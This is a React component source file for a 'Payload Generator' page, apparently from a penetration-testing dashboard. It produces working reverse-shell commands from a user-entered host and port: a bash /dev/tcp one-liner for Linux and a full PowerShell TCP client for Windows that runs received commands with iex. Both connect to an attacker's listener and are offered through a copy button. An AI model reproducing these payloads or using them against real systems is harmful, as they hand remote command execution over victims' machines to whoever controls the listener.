"use client";

import { useState } from "react";
import { Copy, Check } from "lucide-react";

export function Payloads() {
  const [copied, setCopied] = useState(false);
  const [config, setConfig] = useState({
    os_type: "Linux",
    lhost: "10.10.10.10",
    lport: "4444",
  });

  const payloadExamples = {
    Linux: `bash -i >& /dev/tcp/${config.lhost}/${config.lport} 0>&1`,
    Windows: `powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('${config.lhost}',${config.lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`,
  };

  const payload =
    payloadExamples[config.os_type as keyof typeof payloadExamples];

  const handleCopy = () => {
    navigator.clipboard.writeText(payload);
    setCopied(true);
    setTimeout(() => setCopied(false), 2000);
  };

  return (
    <div className="p-8 space-y-6">
      <div>
        <h1 className="text-3xl font-bold">Payload Generator</h1>
        <p className="text-gray-500 mt-1">
          Generate payloads for various operating systems
        </p>
      </div>

      <div className="bg-[var(--card-bg)] rounded-lg border border-[var(--border)] p-6 max-w-3xl">
        <h3 className="font-semibold mb-4">Configuration</h3>

        <div className="grid grid-cols-3 gap-4 mb-6">
          <div>
            <label className="block text-sm font-medium mb-2">OS Type</label>
            <select
              value={config.os_type}
              onChange={(e) => setConfig({ ...config, os_type: e.target.value })}
              className="w-full px-3 py-2 bg-[var(--background)] border border-[var(--border)] rounded-lg focus:outline-none focus:ring-2 focus:ring-primary"
            >
              <option value="Linux">Linux</option>
              <option value="Windows">Windows</option>
            </select>
          </div>

          <div>
            <label className="block text-sm font-medium mb-2">LHOST</label>
            <input
              type="text"
              value={config.lhost}
              onChange={(e) => setConfig({ ...config, lhost: e.target.value })}
              className="w-full px-3 py-2 bg-[var(--background)] border border-[var(--border)] rounded-lg focus:outline-none focus:ring-2 focus:ring-primary font-mono"
            />
          </div>

          <div>
            <label className="block text-sm font-medium mb-2">LPORT</label>
            <input
              type="text"
              value={config.lport}
              onChange={(e) => setConfig({ ...config, lport: e.target.value })}
              className="w-full px-3 py-2 bg-[var(--background)] border border-[var(--border)] rounded-lg focus:outline-none focus:ring-2 focus:ring-primary font-mono"
            />
          </div>
        </div>

        <div>
          <div className="flex items-center justify-between mb-2">
            <label className="block text-sm font-medium">Generated Payload</label>
            <button
              onClick={handleCopy}
              className="flex items-center gap-2 px-3 py-1 bg-[var(--hover-bg)] hover:bg-[var(--border)] rounded text-sm transition-colors"
            >
              {copied ? (
                <>
                  <Check size={14} />
                  Copied!
                </>
              ) : (
                <>
                  <Copy size={14} />
                  Copy
                </>
              )}
            </button>
          </div>
          <div className="p-4 bg-black/30 rounded-lg border border-[var(--border)] font-mono text-sm overflow-x-auto">
            {payload}
          </div>
        </div>
      </div>
    </div>
  );
}
